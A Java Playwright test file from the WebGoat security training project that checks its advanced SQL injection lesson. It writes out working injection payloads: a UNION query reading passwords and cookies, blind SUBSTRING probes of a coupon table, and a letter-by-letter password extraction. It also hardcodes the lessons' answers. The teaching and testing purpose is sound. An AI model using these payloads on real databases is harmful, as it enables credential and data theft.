/*
 * SPDX-FileCopyrightText: Copyright © 2026 WebGoat authors
 * SPDX-License-Identifier: GPL-2.0-or-later
 */
package org.owasp.webgoat.playwright.webgoat.lessons;

import static com.microsoft.playwright.assertions.PlaywrightAssertions.assertThat;

import com.microsoft.playwright.Browser;
import com.microsoft.playwright.Locator;
import com.microsoft.playwright.options.AriaRole;
import org.junit.jupiter.api.AfterEach;
import org.junit.jupiter.api.BeforeEach;
import org.junit.jupiter.api.DisplayName;
import org.junit.jupiter.api.Test;
import org.owasp.webgoat.playwright.webgoat.PlaywrightTest;
import org.owasp.webgoat.playwright.webgoat.helpers.Authentication;
import org.owasp.webgoat.playwright.webgoat.pages.lessons.AssignmentPage;

class SqlInjectionAdvancedLessonUITest extends PlaywrightTest {

  private AssignmentPage lesson;

  @BeforeEach
  void openLesson(Browser browser) {
    lesson = new AssignmentPage(Authentication.sylvester(browser));
    lesson.openReset("SqlInjectionAdvanced");
  }

  @AfterEach
  void noPageErrors() {
    lesson.assertNoPageErrors();
  }

  @Test
  @DisplayName("a union query shows the password of Dave")
  void readPassword() {
    lesson.goToPage(3);
    lesson.field("userid_6a").fill("Smith");
    lesson.button("Get Account Info").click();
    assertThat(lesson.output()).isVisible();
    lesson.assertNotSolved(3);

    lesson
        .field("userid_6a")
        .fill(
            "Smith' union select userid,user_name,user_name,user_name,password,cookie,userid"
                + " from user_system_data --");
    lesson.button("Get Account Info").click();
    assertThat(lesson.feedback()).containsText("passW0rD");
    lesson.assertSolved(3);

    lesson.field("userid_6b").fill("wrong");
    lesson.button("Check Password").click();
    assertThat(lesson.feedback()).containsText("not correct");
    lesson.field("userid_6b").fill("passW0rD");
    lesson.button("Check Password").click();
    assertThat(lesson.feedback()).containsText("Congratulations");
  }

  @Test
  @DisplayName("the stock check answers true or false questions about the staff coupon")
  void readStaffCouponBlind() {
    lesson.goToPage(5);
    var page = lesson.getVisibleLessonPage();
    Locator stock = page.locator("#blind-stock-result");
    page.getByRole(AriaRole.BUTTON, new Locator.GetByRoleOptions().setName("#3 Hay bale")).click();
    assertThat(stock).hasAttribute("data-state", "out");

    var wrong = "4 AND SUBSTRING((SELECT code FROM staff_coupons),1,1) = 'a'";
    lesson.field("article_id").fill(wrong);
    lesson.button("Check stock").click();
    assertThat(stock).hasAttribute("data-state", "out");
    assertThat(stock).containsText("Not in stock");
    assertThat(stock.locator("code")).hasText(wrong);

    var right = "4 AND SUBSTRING((SELECT code FROM staff_coupons),1,1) = 'w'";
    lesson.field("article_id").fill(right);
    lesson.button("Check stock").click();
    assertThat(stock).hasAttribute("data-state", "in");
    assertThat(stock.locator("code")).hasText(right);
    assertThat(page.locator("#blind-stock-history > li")).hasCount(3);

    lesson.field("coupon_code").fill("wrong");
    lesson.button("Redeem").click();
    assertThat(lesson.feedback()).containsText("not the staff discount code");
    lesson.assertNotSolved(5);
    lesson.field("coupon_code").fill("wolfpack7");
    lesson.button("Redeem").click();
    lesson.assertSolved(5);
  }

  @Test
  @DisplayName("the register form tells whether a guessed letter is right")
  void findPasswordOfTom() {
    lesson.goToPage(6);
    lesson.getVisibleLessonPage().getByText("Register", exact()).click();
    var start = new StringBuilder();
    for (char letter : "this".toCharArray()) {
      register("tom' AND substring(password,%d,1)='%s".formatted(start.length() + 1, '#'));
      assertThat(lesson.feedback()).containsText("created");
      register("tom' AND substring(password,%d,1)='%s".formatted(start.length() + 1, letter));
      assertThat(lesson.feedback()).containsText("already exists");
      start.append(letter);
    }

    lesson.getVisibleLessonPage().getByText("Login", exact()).click();
    lesson.field("username_login").fill("tom");
    lesson.field("password_login").fill(start + "isasecretfortomonly");
    lesson.button("Log In").click();

    lesson.assertSolved(6);
  }

  @Test
  @DisplayName("the quiz marks wrong and correct answers")
  void solveQuiz() {
    lesson.goToPage(7);
    lesson.answerQuiz(0, 2, 1, 2, 3);
    assertThat(lesson.quizQuestions("incorrect")).hasCount(1);
    lesson.assertNotSolved(7);

    lesson.answerQuiz(3, 2, 1, 2, 3);
    assertThat(lesson.quizQuestions("correct")).hasCount(5);
    lesson.assertSolved(7);
  }

  private Locator.GetByTextOptions exact() {
    return new Locator.GetByTextOptions().setExact(true);
  }

  private void register(String username) {
    lesson.field("username_reg").fill(username);
    lesson.field("email_reg").fill("someone@example.com");
    lesson.field("password_reg").fill("password");
    lesson.field("confirm_password_reg").fill("password");
    lesson.button("Register Now").click();
  }
}
